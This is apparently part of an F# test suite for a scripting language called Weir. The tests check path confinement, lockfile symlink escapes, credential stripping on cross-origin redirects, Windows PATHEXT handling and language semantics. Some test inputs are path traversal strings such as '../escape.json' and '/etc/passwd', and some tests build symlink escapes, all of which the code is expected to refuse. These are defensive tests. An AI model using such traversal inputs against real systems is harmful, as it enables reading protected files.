                    "http://h/lib/%2E%2E/outside.weir"
                    "http://h/lib/.%2e/outside.weir"
                    "http://h/lib/sub/%2e%2e/%2e%2e/outside.weir"
                    "http://h/lib/..\\..\\outside.weir"
                    "http://h/lib/../outside.weir"
                    "http://other/lib/a.weir"
                    "https://h/lib/a.weir"
                    "http://h:81/lib/a.weir"
                    "http://u@h/lib/a.weir"
                ] do
                Expect.isFalse (under out) out

            Expect.isFalse (Weir.Contracts.urlUnder "http://h/lib" "http://h/lib/a.weir") "a base is a directory"
        }
        test "weir:<name> resolves <name>.weir, then <name>/ by its lock entry, then types/; faults are named" {
            withTempDir "weir-closure-resolve" (fun td ->
                System.IO.Directory.CreateDirectory(System.IO.Path.Combine(td, ".git"))
                |> ignore

                let wd = System.IO.Path.Combine(td, ".weir")
                let mdir = System.IO.Path.Combine(wd, "modules", "m")

                System.IO.Directory.CreateDirectory(System.IO.Path.Combine(mdir, "lib"))
                |> ignore

                System.IO.Directory.CreateDirectory(System.IO.Path.Combine(wd, "types"))
                |> ignore

                let main = System.IO.Path.Combine(td, "main.weir")

                let errs lines =
                    errorsIn main lines |> List.map (fun d -> d.Message)

                System.IO.File.WriteAllText(System.IO.Path.Combine(mdir, "lib", "a.weir"), modText "A" [])

                System.IO.File.WriteAllText(
                    System.IO.Path.Combine(mdir, "entry.weir"),
                    "module Entry\n\nimport \"./lib/a.weir\" as A\n\n/// y\npub let g (x: int) : int = A.f x\n"
                )

                let usage = [ "import \"weir:m\" as M"; "print (show (M.g 1))" ]

                Expect.exists
                    (errs usage)
                    (fun m -> m.Contains "the lock has no entry for")
                    "a directory with no lock entry"

                let files = [
                    "entry.weir",
                    Weir.Contracts.sha256Hex (System.IO.File.ReadAllBytes(System.IO.Path.Combine(mdir, "entry.weir")))
                    "lib/a.weir",
                    Weir.Contracts.sha256Hex (
                        System.IO.File.ReadAllBytes(System.IO.Path.Combine(mdir, "lib", "a.weir"))
                    )
                ]

                Weir.Contracts.writeLock wd [ closureEntry files ]
                Expect.isEmpty (errs usage) "the directory resolves through the lock's entry"

                System.IO.File.WriteAllText(System.IO.Path.Combine(wd, "modules", "m.weir"), modText "M" [])

                Expect.exists
                    (errs usage)
                    (fun m -> m.Contains "names two vendored forms")
                    "<name>.weir beside <name>/"

                System.IO.File.Delete(System.IO.Path.Combine(wd, "modules", "m.weir"))

                System.IO.File.WriteAllText(
                    System.IO.Path.Combine(wd, "types", "m.weir"),
                    "module M\npub type T = { a: int }\n"
                )

                Expect.exists
                    (errs usage)
                    (fun m -> m.Contains "names two vendored files")
                    "<name>/ beside types/<name>.weir"

                System.IO.Directory.Delete(mdir, true)
                Expect.isEmpty (errs [ "import \"weir:m\" as M"; "print (show { a = 1 })" ]) "types/ last")
        }
    ]

let lockfileSymlinkConfinementTests =
    // DA-04 [D:lockfile-symlink-confinement]: confineUnder is lexical, so a
    // lexically-clean path escapes through a symlinked component. entryDest
    // now runs the real-path gate too — probe confineRealUnder directly
    // (POSIX symlinks; skipped on Windows).
    let mkEntry path : Weir.Contracts.LockEntry = {
        Kind = "schema"
        Name = "n"
        Url = "http://x"
        Sha256 = "0"
        Path = path
        Version = None
        Closure = None
        Source = None
    }

    testList "lockfile symlink confinement [D:lockfile-symlink-confinement]" [
        test "entryDest refuses a symlinked INTERMEDIATE dir escaping .weir/ (DA-04)" {
            if System.OperatingSystem.IsWindows() then
                ()
            else
                let baseDir = tempPath "weir-da04"

                let weirDir = System.IO.Path.Combine(baseDir, ".weir")
                let outside = System.IO.Path.Combine(baseDir, "OUTSIDE")
                System.IO.Directory.CreateDirectory weirDir |> ignore
                System.IO.Directory.CreateDirectory outside |> ignore

                try
                    // .weir/schemas is a symlink to a dir outside .weir/
                    System.IO.Directory.CreateSymbolicLink(System.IO.Path.Combine(weirDir, "schemas"), outside)
                    |> ignore

                    // the lock path is lexically clean — no `..`, not absolute
                    match Weir.Contracts.entryDest weirDir (mkEntry "schemas/n.json") with
                    | Ok d -> failtest $"a symlinked intermediate dir must refuse, got {d}"
                    | Error msg ->
                        Expect.stringContains msg "schema n" "the refusal names the entry"
                        Expect.stringContains msg "escapes .weir/" "and names the escape"
                finally
                    try
                        System.IO.Directory.Delete(baseDir, true)
                    with _ ->
                        ()
        }
        test "confineRealUnder refuses a symlinked FINAL component escaping out" {
            if System.OperatingSystem.IsWindows() then
                ()
            else
                let baseDir = tempPath "weir-da04b"

                let weirDir = System.IO.Path.Combine(baseDir, ".weir")
                let schemas = System.IO.Path.Combine(weirDir, "schemas")
                let outside = System.IO.Path.Combine(baseDir, "OUTSIDE")
                System.IO.Directory.CreateDirectory schemas |> ignore
                System.IO.Directory.CreateDirectory outside |> ignore

                try
                    // the leaf itself is a link pointing to a file outside
                    let leak = System.IO.Path.Combine(outside, "leak.json")
                    System.IO.File.WriteAllText(leak, "{}")
                    let leaf = System.IO.Path.Combine(schemas, "n.json")
                    System.IO.File.CreateSymbolicLink(leaf, leak) |> ignore

                    match Weir.Contracts.entryDest weirDir (mkEntry "schemas/n.json") with
                    | Ok d -> failtest $"a symlinked final component must refuse, got {d}"
                    | Error msg -> Expect.stringContains msg "escapes .weir/" "the refusal names the escape"
                finally
                    try
                        System.IO.Directory.Delete(baseDir, true)
                    with _ ->
                        ()
        }
        test "a REAL .weir/schemas dir + a clean path still confines (not over-refused)" {
            let baseDir = tempPath "weir-da04c"

            let weirDir = System.IO.Path.Combine(baseDir, ".weir")

            System.IO.Directory.CreateDirectory(System.IO.Path.Combine(weirDir, "schemas"))
            |> ignore

            try
                match Weir.Contracts.entryDest weirDir (mkEntry "schemas/n.json") with
                | Ok _ -> ()
                | Error e -> failtest $"a real directory + clean path must confine: {e}"
            finally
                try
                    System.IO.Directory.Delete(baseDir, true)
                with _ ->
                    ()
        }
        test "F1 absolute/`..` traversal is still refused (A+B behavior unchanged)" {
            let baseDir = tempPath "weir-da04d"

            let weirDir = System.IO.Path.Combine(baseDir, ".weir")
            System.IO.Directory.CreateDirectory weirDir |> ignore

            try
                for bad in [ "../escape.json"; "/etc/passwd" ] do
                    match Weir.Contracts.entryDest weirDir (mkEntry bad) with
                    | Ok d -> failtest $"'{bad}' must still refuse, got {d}"
                    | Error msg -> Expect.stringContains msg "follows from the kind and the name" "refused by its shape"
            finally
                try
                    System.IO.Directory.Delete(baseDir, true)
                with _ ->
                    ()
        }
        test "writeConfined writes a READABLE file (mode is sane, not zero) [D:lockfile-symlink-confinement]" {
            // the variadic-open mode regression: on ARM64 macOS the fixed-
            // signature open(2) supplied a garbage mode_t (stack-passed
            // variadic arg), so the leaf could land unreadable and a later
            // read (verify) failed with Permission denied. fchmod on the
            // open fd makes 0o644 reliable — the file must read back.
            let baseDir = tempPath "weir-da04e"

            let weirDir = System.IO.Path.Combine(baseDir, ".weir")

            System.IO.Directory.CreateDirectory(System.IO.Path.Combine(weirDir, "schemas"))
            |> ignore

            let dest = System.IO.Path.Combine(weirDir, "schemas", "k8s-configmap.json")
            let payload = System.Text.Encoding.UTF8.GetBytes "{\"ok\":true}"

            try
                match Weir.Contracts.writeConfined weirDir dest payload with
                | Error e -> failtest $"writeConfined must succeed under a real .weir/: {e}"
                | Ok() ->
                    // the exact CI failure was File.ReadAllBytes → Permission
                    // denied; the file must read back identically
                    let back = System.IO.File.ReadAllBytes dest
                    Expect.equal back payload "the written file reads back byte-identical"

                    if not (System.OperatingSystem.IsWindows()) then
                        // the permission bits must be 0o644 (fchmod took) —
                        // owner read+write, group/other read
                        let mode = (System.IO.File.GetUnixFileMode dest)

                        let expected =
                            System.IO.UnixFileMode.UserRead
                            ||| System.IO.UnixFileMode.UserWrite
                            ||| System.IO.UnixFileMode.GroupRead
                            ||| System.IO.UnixFileMode.OtherRead

                        Expect.equal mode expected "the leaf is 0o644, not a garbage/zero mode"
            finally
                try
                    System.IO.Directory.Delete(baseDir, true)
                with _ ->
                    ()
        }
        test "writeConfined TRUNCATES a longer existing file (no stale tail) [D:lockfile-symlink-confinement]" {
            // the open(2) flag regression: the hardcoded Linux O_CREAT/O_TRUNC
            // meant the wrong bits on macOS, so O_TRUNC never set — a re-write
            // over an existing longer file (restore repairing a tampered vendored
            // file) left stale trailing bytes → hash mismatch. The result must be
            // exactly the new bytes. Passes on Linux either way; guards the flags.
            let baseDir = tempPath "weir-da04t"

            let weirDir = System.IO.Path.Combine(baseDir, ".weir")

            System.IO.Directory.CreateDirectory(System.IO.Path.Combine(weirDir, "schemas"))
            |> ignore

            let dest = System.IO.Path.Combine(weirDir, "schemas", "k8s-configmap.json")

            // a longer tampered file already on disk (the restore-repair case)
            let longer =
                System.Text.Encoding.UTF8.GetBytes
                    "{\"tampered\":true,\"padding\":\"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\"}"

            let shorter = System.Text.Encoding.UTF8.GetBytes "{\"ok\":true}"

            try
                System.IO.File.WriteAllBytes(dest, longer)

                match Weir.Contracts.writeConfined weirDir dest shorter with
                | Error e -> failtest $"writeConfined must succeed over an existing file: {e}"
                | Ok() ->
                    let back = System.IO.File.ReadAllBytes dest
                    // exactly the new bytes — no truncation bug would leave the
                    // longer file's trailing bytes after the shorter write
                    Expect.equal back shorter "the re-written file is truncated to exactly the new bytes"
                    Expect.equal back.Length shorter.Length "no stale trailing bytes remain"
            finally
                try
                    System.IO.Directory.Delete(baseDir, true)
                with _ ->
                    ()
        }
        // ---- DA-05: the contract-fetch client drops credentials on a
        // cross-origin redirect [D:contract-redirect] ----
        test "fetchBytesWith drops PRIVATE-TOKEN across a cross-origin redirect; a control header crosses" {
            // origin A (127.0.0.1) 302s to origin B (localhost) — a
            // different origin by host. B records what arrived. The bare
            // HttpClient re-sent PRIVATE-TOKEN here (DA-05); the explicit
            // follow must drop it while a non-credential control crosses.
            let portA = 8621
            let portB = 8622
            let received = System.Collections.Generic.List<string>()

            let a = new System.Net.HttpListener()
            a.Prefixes.Add $"http://127.0.0.1:{portA}/"
            let b = new System.Net.HttpListener()
            b.Prefixes.Add $"http://localhost:{portB}/"

            a.Start()
            b.Start()

            let aLoop =
                System.Threading.Thread(fun () ->
                    try
                        let ctx = a.GetContext()
                        ctx.Response.StatusCode <- 302
                        ctx.Response.Headers.Add("Location", $"http://localhost:{portB}/dest")
                        ctx.Response.Close()
                    with _ ->
                        ())

            let bLoop =
                System.Threading.Thread(fun () ->
                    try
                        let ctx = b.GetContext()

                        for k in ctx.Request.Headers.AllKeys do
                            match ctx.Request.Headers.Get k with
                            | null -> ()
                            | v -> received.Add $"{k}: {v}"

                        let bytes = System.Text.Encoding.UTF8.GetBytes "landed"
                        ctx.Response.OutputStream.Write(bytes, 0, bytes.Length)
                        ctx.Response.Close()
                    with _ ->
                        ())

            aLoop.IsBackground <- true
            bLoop.IsBackground <- true
            aLoop.Start()
            bLoop.Start()

            try
                let result =
                    Weir.Contracts.fetchBytesWith
                        [
                            ("PRIVATE-TOKEN", "SECRET-GITLAB-TOKEN")
                            ("Authorization", "Bearer SECRET-GH-TOKEN")
                            ("X-Control", "keepme")
                        ]
                        $"http://127.0.0.1:{portA}/start"

                match result with
                | Ok(bytes, _) ->
                    Expect.equal
                        (System.Text.Encoding.UTF8.GetString bytes)
                        "landed"
                        "the redirect is followed to origin B"
                | Error e -> failtest $"the cross-origin fetch should succeed: {e}"

                aLoop.Join 2000 |> ignore
                bLoop.Join 2000 |> ignore

                let arrived = String.concat "\n" received

                Expect.isFalse
                    (arrived.ToLowerInvariant().Contains "private-token")
                    $"PRIVATE-TOKEN must NOT reach the cross-origin target (DA-05), arrived:\n{arrived}"

                Expect.isFalse
                    (arrived.ToLowerInvariant().Contains "authorization")
                    $"Authorization must NOT reach the cross-origin target, arrived:\n{arrived}"

                Expect.stringContains
                    arrived
                    "X-Control: keepme"
                    "a non-credential control header still crosses (the drop is credential-specific)"
            finally
                a.Stop()
                b.Stop()
                (a :> System.IDisposable).Dispose()
                (b :> System.IDisposable).Dispose()
        }
    ]

let windowsV1Tests =
    // PATH is process-global — the probes mutate and restore it, so the
    // list is sequenced like every other env-mutating list in the suite
    testSequenced
    <| testList "Windows v1 platform arms" [
        test "PATHEXT: a bare name resolves through its extension on Windows ONLY" {
            let dir = weirPath (tempPath "weir-px")

            Directory.CreateDirectory dir |> ignore
            File.WriteAllText(Path.Combine(dir, "weirpxprobe.exe"), "")
            let oldPath = System.Environment.GetEnvironmentVariable "PATH"

            try
                System.Environment.SetEnvironmentVariable("PATH", dir + string Path.PathSeparator + oldPath)
                Weir.Extern.refresh ()
                Expect.isTrue (Weir.Extern.exists "weirpxprobe.exe") "the name as-given always resolves"

                Expect.equal
                    (Weir.Extern.exists "weirpxprobe")
                    (System.OperatingSystem.IsWindows())
                    "bare-name resolution is the PATHEXT arm: Windows yes, POSIX no"

                // .BAT rides the same arm (CreateProcess runs batch
                // files directly — no cmd /c synthesis) [D:windows-s2]
                File.WriteAllText(Path.Combine(dir, "weirbatprobe.bat"), "")

                Expect.equal
                    (Weir.Extern.exists "weirbatprobe")
                    (System.OperatingSystem.IsWindows())
                    "bare .bat resolution: Windows yes, POSIX no"

                // the list is read from the environment, not hardcoded
                // [D:windows-s2]: a custom extension resolves iff the
                // platform honours PATHEXT at all
                let oldExts = System.Environment.GetEnvironmentVariable "PATHEXT"

                try
                    System.Environment.SetEnvironmentVariable("PATHEXT", ".XYZ")
                    File.WriteAllText(Path.Combine(dir, "weircustomext.xyz"), "")

                    Expect.equal
                        (Weir.Extern.exists "weircustomext")
                        (System.OperatingSystem.IsWindows())
                        "a custom PATHEXT entry resolves on Windows only"
                finally
                    System.Environment.SetEnvironmentVariable("PATHEXT", oldExts)
            finally
                System.Environment.SetEnvironmentVariable("PATH", oldPath)
                Weir.Extern.refresh ()
        }
        test "PATH separator is the platform's own (Extern splits on Path.PathSeparator)" {
            let dir = weirPath (tempPath "weir-ps")

            Directory.CreateDirectory dir |> ignore
            File.WriteAllText(Path.Combine(dir, "weirpsprobe"), "")
            let oldPath = System.Environment.GetEnvironmentVariable "PATH"

            try
                // prepend, never replace: PATH is process-global and
                // `testSequenced` does not isolate it under the YoloDev
                // TestSdk (a bare `PATH := dir` raced concurrent spawns
                // into "sh not found"). The prepended probe dir still
                // forces a real Path.PathSeparator split to find the probe.
                System.Environment.SetEnvironmentVariable("PATH", dir + string Path.PathSeparator + oldPath)
                Weir.Extern.refresh ()
                Expect.isTrue (Weir.Extern.exists "weirpsprobe") "a prepended PATH entry resolves through the split"
            finally
                System.Environment.SetEnvironmentVariable("PATH", oldPath)
                Weir.Extern.refresh ()
        }
        test "env lookup carries the platform's case rule through Env.tryGet" {
            System.Environment.SetEnvironmentVariable("WEIR_CASE_PROBE", "here")

            try
                let got = run "Env.tryGet \"weir_case_probe\""

                let expected =
                    if System.OperatingSystem.IsWindows() then
                        VUnion("Some", Some(VStr "here"))
                    else
                        VUnion("None", None)

                Expect.equal got expected "Windows env is case-insensitive; POSIX is not"
            finally
                System.Environment.SetEnvironmentVariable("WEIR_CASE_PROBE", null)
        }
        test "a genuinely-missing command still misses (PATHEXT adds, never invents)" {
            Expect.isFalse (Weir.Extern.exists "weir-definitely-absent-xyzzy") ""
        }
        test "add's raw-URL hint rewrites blob pages; teaches generically otherwise [D:add-validates]" {
            Expect.stringContains
                (Weir.Contracts.rawUrlHint "https://github.com/acme/schemas/blob/main/svc.json")
                "https://raw.githubusercontent.com/acme/schemas/main/svc.json"
                "github rewrite"

            Expect.stringContains
                (Weir.Contracts.rawUrlHint "https://gitlab.com/grp/sub/proj/-/blob/main/svc.json")
                "https://gitlab.com/grp/sub/proj/-/raw/main/svc.json"
                "gitlab rewrite (subgroups ride the greedy group)"

            Expect.stringContains (Weir.Contracts.rawUrlHint "https://example.com/x.json") "use the raw URL" "generic"
        }
        test "a module spec refused as typed is told without a request [D:cli-values-usage]" {
            for spec, path, says in
                [
                    "github.com/acme/lib/x.weir@v1", None, "needs the // repo/path separator"
                    "github.com/acme/lib//x.weir", None, "an explicit @ref is required"
                    "github.com//x.weir@v1", None, "has no repo part"
                    "sr.ht/a/b//x.weir@v1", None, "unknown host 'sr.ht'"
                    "github.com/acme/lib//x.weir@v1", Some "y.weir", "--path goes with a raw root URL"
                    "https://h/base?x=1", Some "lib/x.weir", "without a query or fragment"
                ] do
                match Weir.Contracts.moduleSpecRefusal spec path with
                | Some e -> Expect.stringContains e says spec
                | None -> failtest $"{spec}: expected a refusal"

            for spec, path in
                [
                    "github.com/acme/lib//x.weir@main", None
                    "gitlab.com/g/sub/repo//lib/x.weir@v1.2.0", None
                    "https://h/base/x.weir", None
                    "https://h/base", Some "lib/x.weir"
                ] do
                Expect.isNone (Weir.Contracts.moduleSpecRefusal spec path) $"{spec}: only the host can say"
        }
        test "schema add refuses a local path or file:// URL by usage, writing nothing [D:http-url-refused]" {
            let dir =
                System.IO.Path.Combine(System.IO.Path.GetTempPath(), $"weir-add-{System.Guid.NewGuid():N}")

            let weirDir = System.IO.Path.Combine(dir, ".weir")

            for u in [ "/srv/schemas/cm.json"; "file:///srv/schemas/cm.json" ] do
                Expect.equal
                    (Weir.Contracts.addFetched weirDir "schema" "cm" u)
                    (Error $"schema add takes an http(s) URL; got '{u}'")
                    u

            Expect.isFalse (System.IO.Directory.Exists dir) "nothing was written"
        }
        test "LSP uri/path ROUND-TRIPS on this platform (spaces + non-ASCII)" {
            // the acceptance is identity both ways [D:windows-s3] — a
            // one-way fix is how the mirror bug survives
            let native =
                if System.OperatingSystem.IsWindows() then
                    "C:\\a b\\wé.weir"
                else
                    "/a b/wé.weir"

            let uri = Weir.Lsp.pathToUri native
            Expect.stringContains uri "%20" "spaces percent-encode"
            Expect.isTrue (uri.StartsWith "file:///") "file scheme, empty host"
            Expect.equal (Weir.Lsp.uriToPath uri) native "round-trip identity"

            // the crash shape: a bare drive path must convert, not throw
            Expect.isTrue ((Weir.Lsp.pathToUri "C:\\x\\y.weir").StartsWith "file:///c:/") "drive lowercases on the wire"

            // the VS Code spelling with an encoded drive colon decodes
            let vp = Weir.Lsp.uriToPath "file:///c%3A/a/b.weir"

            if System.OperatingSystem.IsWindows() then
                Expect.equal vp "C:\\a\\b.weir" "encoded drive colon accepted"
            else
                Expect.equal vp "/c:/a/b.weir" "POSIX keeps the literal path"
        }
    ]

let hunt4Tests =
    let runFile (lines: string list) : int =
        let path = tempPath "weir-hunt4" + ".weir"
        File.WriteAllLines(path, lines)

        try
            Weir.Script.run path []
        finally
            File.Delete path

    let caps (lines: string list) : string =
        let _, pairs, _, _, _ = Weir.Analyze.analyzeLines "hunt4.weir" lines

        Weir.Can.collect "hunt4.weir" (Weir.Can.ofChecked pairs)
        |> Weir.Can.renderHuman "hunt4.weir"

    testSequenced
    <| testList "hunt 4 findings" [
        test "readonly refuses File.writeBytes [D:pure-stage2]" {
            mustSayIn
                "pin.weir"
                [
                    "let x ="
                    "    readonly"
                    "        File.writeBytes \"out.bin\" (Str.toUtf8 \"x\")"
                    "        1"
                    "print (show x)"
                ]
                "'File.writeBytes' writes the filesystem"
                "a byte write is a filesystem write"
        }
        test "every File/Dir member has a side in the partition [D:can-report]" {
            // a new member must be placed: a write joins Effects.fsWriteMembers,
            // a read this list — the report and `readonly` both read the result
            let reads =
                Set [
                    "File.exists"
                    "File.isExecutable"
                    "File.mode"
                    "File.read"
                    "File.readBytes"
                    "File.readBytesAt"
                    "File.readFrom"
                    "File.readSecret"
                    "File.sha1"
                    "File.sha256"
                    "File.size"
                    "File.stat"
                    "Dir.exists"
                    "Dir.list"
                    "Dir.entries"
                ]

            let members =
                [ "File"; "Dir" ]
                |> List.collect (fun m ->
                    Weir.Builtins.typeEnv.Modules
                    |> Map.tryFind m
                    |> Option.map (fun ms -> ms |> Map.toList |> List.map (fun (n, _) -> $"{m}.{n}"))
                    |> Option.defaultValue [])

            Expect.isNonEmpty members "the File/Dir members are in the type environment"

            for m in members do
                let isWrite = Weir.Effects.effectClass m = Some Weir.Effects.Mutation
                Expect.isTrue (isWrite <> reads.Contains m) $"{m}: a write xor a listed read (write={isWrite})"
        }
        test "--can reports deletes, moves, byte writes and cd [D:can-report]" {
            let out =
                caps [
                    "File.delete \"/x/a\""
                    "File.move \"/x/b\" \"/x/c\""
                    "File.writeBytes \"/x/d\" (Str.toUtf8 \"x\")"
                    "cd \"/var\""
                    "let n = File.readBytes \"/x/e\" |> Bytes.length"
                    "print $\"{n} {ls |> Seq.length}\""
                ]

            for needle in
                [
                    "File.delete /x/a"
                    "File.move /x/b"
                    "File.writeBytes /x/d"
                    "changes the working directory (cd)"
                    "File.readBytes /x/e"
                    "ls (the working directory)"
                ] do
                Expect.stringContains out needle "the capability is reported"
        }
        test "--can renders a literal's control characters visibly [D:error-data-escape]" {
            let out = caps [ "File.write \"/tmp/ok\\n  nothing else\" [\"x\"]" ]
            Expect.stringContains out "/tmp/ok\\x0a  nothing else" "the newline is shown, not written"
        }
        test "--can reports a reified command's env overlay [D:can-report]" {
            let out =
                caps [
                    "let e = Env.ofPairs [(\"K\", \"v\")]"
                    "let z = $e(sh -c \"true\" | complete)"
                    "print (show z.ok)"
                ]

            Expect.stringContains out "sets K for children (env sigil)" "the overlay is reported"
        }
        test "a nullary case takes a guard" {
            Expect.equal
                (runFile [
                    "type L = Debug | Info | Warn"
                    "let f l n = match l with | Debug | Info when n > 0 -> 1 | Warn when n > 0 -> 2 | _ -> 3"
                    "let g = function | None when 1 == 1 -> 1 | _ -> 2"
                    "if f Info 1 <> 1 then exit 3"
                    "if f Warn 1 <> 2 then exit 4"
                    "if f Warn 0 <> 3 then exit 5"
                    "if g None <> 1 then exit 6"
                ])
                0
                "| None when …, | A | B when …, in match and function"
        }
        test "a name starting with a declaration keyword heads a statement" {
            Expect.equal
                (runFile [
                    "let modules = [\"a\"]"
                    "modules |> Seq.iter (fun m ->"
                    "    let y = <<<"
                    "        x"
                    "    if (y |> Seq.head) + m <> \"xa\" then exit 3)"
                    "let typed = 1"
                    "let imports = [typed]"
                    "imports |> Seq.iter (fun i -> if i <> 1 then exit 4)"
                ])
                0
                "modules / typed / imports are ordinary names"

            for head in [ "type-check"; "module-assistant"; "import-im6"; "try-x"; "return-code" ] do
                let ds = diagsIn "pin.weir" [ $"{head} --flag" ]

                Expect.isTrue
                    (ds |> List.forall (fun d -> d.Severity <> "error"))
                    $"{head} is a command word: {ds |> List.map _.Message}"
        }
        test "a REPL ^C stops computation at a call and in a long range [D:repl-interrupt-compute]" {
            for src in
                [
                    "Seq.initInfinite id |> Seq.length"
                    "Seq.initInfinite (fun i -> i + 1) |> Seq.length"
                    "[1..9000000000000] |> Seq.sum"
                ] do
                Weir.Session.beginReplEval ()

                try
                    let sw = System.Diagnostics.Stopwatch.StartNew()

                    System.Threading.Tasks.Task.Run(fun () ->
                        System.Threading.Thread.Sleep 200
                        Weir.Session.interruptRepl ())
                    |> ignore

                    Expect.throwsT<Weir.Session.Interrupted> (fun () -> run src |> ignore) src
                    Expect.isLessThan sw.ElapsedMilliseconds 10000L "cut, not run to the end"
                finally
                    Weir.Session.endReplEval ()
        }
        test "an ordering operator on a generic ordered type demands the instance [D:derived-ord]" {
            mustSayIn
                "pin.weir"
                [
                    "type K<'a> = { [<Ord 1>] f: 'a }"
                    "print ({ f = Seq.ofList [1] } < { f = Seq.ofList [2] })"
                ]
                "operator '<' is not defined for K<seq<int>>"
                "a seq member does not order"

            mustSayIn
                "pin.weir"
                [
                    "type B<'a> = | [<Ord 1>] Box of 'a | [<Ord 2>] Nil"
                    "print (Box (1, Seq.ofList [2]) >= Box (2, Seq.ofList [1]))"
                ]
                "operator '>=' is not defined for B<int * seq<int>>"
                "a tuple member with a seq part does not order"

            Expect.equal
                (runFile [
                    "type K<'a> = { [<Ord 1>] f: 'a }"
                    "type B<'a> = | [<Ord 1>] Box of 'a | [<Ord 2>] Nil"
                    "if not ({ f = 1 } < { f = 2 }) then exit 3"
                    "if not (Box \"a\" < Nil) then exit 4"
                ])
                0
                "an instance whose members order still compares"
        }
        test "a redirect rewrites only POST to GET on 301/302 [D:secret-redirect]" {
            Expect.equal
                (runFile [
                    "let route = fun rq ->"
                    "    match rq.path with"
                    "    | \"/old\" -> Reply.redirect 302 \"/new\""
                    "    | \"/see\" -> Reply.redirect 303 \"/new\""
                    "    | _ -> Reply.text 200 $\"{rq.method} {rq.body}\""
                    "within serve srv handler=route"
                    "    let base = $\"http://127.0.0.1:{Server.port srv}\""
                    "    let seen req = Http.send req |> _.body |> Str.join \"\""
                    "    if seen (Http.delete $\"{base}/old\") <> \"Delete \" then exit 3"
                    "    if seen { Http.put $\"{base}/old\" with body = Text \"p\" } <> \"Put p\" then exit 4"
                    "    if seen { Http.patch $\"{base}/old\" with body = Text \"p\" } <> \"Patch p\" then exit 5"
                    "    if seen { Http.post $\"{base}/old\" with body = Text \"p\" } <> \"Get \" then exit 6"
                    "    if seen { Http.put $\"{base}/see\" with body = Text \"p\" } <> \"Get \" then exit 7"
                ])
                0
                "DELETE, PUT and PATCH keep their method and body; POST and a 303 become GET"
        }
        test "Yaml.merge applied twice is applied once [D:yaml-nodes]" {
            Expect.equal
                (runFile [
                    "let doc = [\"args:\"; \"  - -v\"; \"  - -v\"; \"  - x\"] |> Yaml.parse"
                    "let p = yaml patch"
                    "    args:"
                    "        - $- -v"
                    "let once = doc |> Yaml.merge p"
                    "let j1 = once |> to json |> Str.join \"\""
                    "if j1 <> \"{\\\"args\\\":[\\\"x\\\"]}\" then exit 3"
                    "if (once |> Yaml.merge p |> to json |> Str.join \"\") <> j1 then exit 4"
                    "let p2 = yaml patch by=name"
                    "    images:"
                    "        - name: app"
                    "          tag: 1"
                    "        - name: app"
                    "          tag: 2"
                    "    xs:"
                    "        - name: $-"
                    "let once2 = [\"a: 1\"] |> Yaml.parse |> Yaml.merge p2"
                    "let j2 = once2 |> to json |> Str.join \"\""
                    "if (once2 |> Yaml.merge p2 |> to json |> Str.join \"\") <> j2 then exit 5"
                ])
                0
                "a tombstone takes every match; a patch's own items meet the merge laws where the target had none"
        }
        test
            "Yaml.merge looks an item up where it scanned for it, and refuses a tree no document holds [D:data-walk-bounded]" {
            // append-if-absent over scalars, and upsert by key: the same
            // answers, and a second application still changes nothing
            let merge (n: int) () =
                Expect.equal
                    (runFile [
                        $"let names = [1..{n}] |> Seq.map (fun i -> $\"n{{i}}\")"
                        "let p = yaml patch"
                        "    xs:"
                        "        for n in names"
                        "            - $n"
                        "let doc = [\"xs:\"; \"  - n1\"; \"  - other\"] |> Yaml.parse"
                        "let once = doc |> Yaml.merge p"
                        "let j1 = once |> to json |> Str.join \"\""
                        "if not (Str.startsWith \"{\\\"xs\\\":[\\\"n1\\\",\\\"other\\\",\\\"n2\\\",\\\"n3\\\"\" j1) then exit 3"
                        "if (once |> Yaml.merge p |> to json |> Str.join \"\") <> j1 then exit 4"
                        "let keyed = yaml patch by=name"
                        "    xs:"
                        "        for n in names"
                        "            - name: $n"
                        "let k1 = [\"xs:\"; \"  - name: n2\"; \"    tag: kept\"] |> Yaml.parse |> Yaml.merge keyed"
                        "let jk = k1 |> to json |> Str.join \"\""
                        "if not (Str.startsWith \"{\\\"xs\\\":[{\\\"name\\\":\\\"n2\\\",\\\"tag\\\":\\\"kept\\\"},{\\\"name\\\":\\\"n1\\\"}\" jk) then exit 5"
                        "if (k1 |> Yaml.merge keyed |> to json |> Str.join \"\") <> jk then exit 6"
                    ])
                    0
                    $"{n} names"

            merge 5 ()
            growsLinearly "a patch of many items" (merge 1500) (merge 15000)

            Expect.equal
                (runFile [
                    "type T = { a: int }"
                    "let deep = [1..600] |> Seq.fold (fun acc _ -> DSeq [acc]) (DInt 1)"
                    "let p = yaml patch"
                    "    a: 1"
                    "let merged = deep |> Yaml.merge p |> try result"
                    "let read = deep |> from node T |> try result"
                    "let says r what ="
                    "    match r with"
                    "    | Error m -> Str.contains what m"
                    "    | Ok _ -> false"
                    "if not (says merged \"Yaml.merge: the document nests deeper than 500 levels\") then exit 3"
                    "if not (says read \"from node: the node nests deeper than 500 levels\") then exit 4"
                ])
                0
                "a tree deeper than the reader reads is an error to catch, in the merge and in from node"
        }
        test "a bound name glued to a dash is subtraction in check and run [D:dash-binding]" {
            // PATH never decides: `count-1` with `count` bound is the same
            // expression to both, whatever is installed
            let src = [
                "let count = 5"
                "let last = count-1"
                "if last + 1 <> 5 then exit 3"
                "if not (count-1 > 0) then exit 4"
                "let f = fun n -> n-1"
                "if f 3 <> 2 then exit 5"
                "let g n m ="
                "    let d = n-m"
                "    d"
                "if g 9 4 <> 5 then exit 6"
            ]

            cleanIn "pin.weir" src "check reads the subtraction"
            Expect.equal (runFile src) 0 "run reads the subtraction"

            // a part nothing knows leaves the word a command
            let ds =
                diagsIn "pin.weir" [ "let docker = \"docker\""; "docker-composezz up"; "print docker" ]

            Expect.exists
                ds
                (fun d -> d.Message.Contains "command not found on PATH: docker-composezz")
                $"docker-composezz stays a command: {ds |> List.map _.Message}"
        }
        test "Table.render takes rows of one type whatever their field order [D:record-order]" {
            Expect.equal
                (runFile [
                    "type R = { b: int; a: int }"
                    "let t = [{ a = 2; b = 1 }; { b = 3; a = 4 }] |> Table.render |> Seq.toList"
                    "if (t |> Seq.length) <> 4 then exit 3"
                    "if (t |> Seq.last |> Str.fields |> Str.join \",\") <> \"4,3\" then exit 4"
                    "let js = [\"[{\\\"name\\\":\\\"a\\\",\\\"email\\\":\\\"a@x\\\"},{\\\"name\\\":\\\"b\\\"},{\\\"email\\\":\\\"c@x\\\",\\\"name\\\":\\\"c\\\"}]\"]"
                    "let u = js |> from json list<{| name: string; email: Option<string> |}> |> Table.render |> Seq.toList"
                    "if (u |> Seq.last |> Str.fields |> Str.join \",\") <> \"c,c@x\" then exit 5"
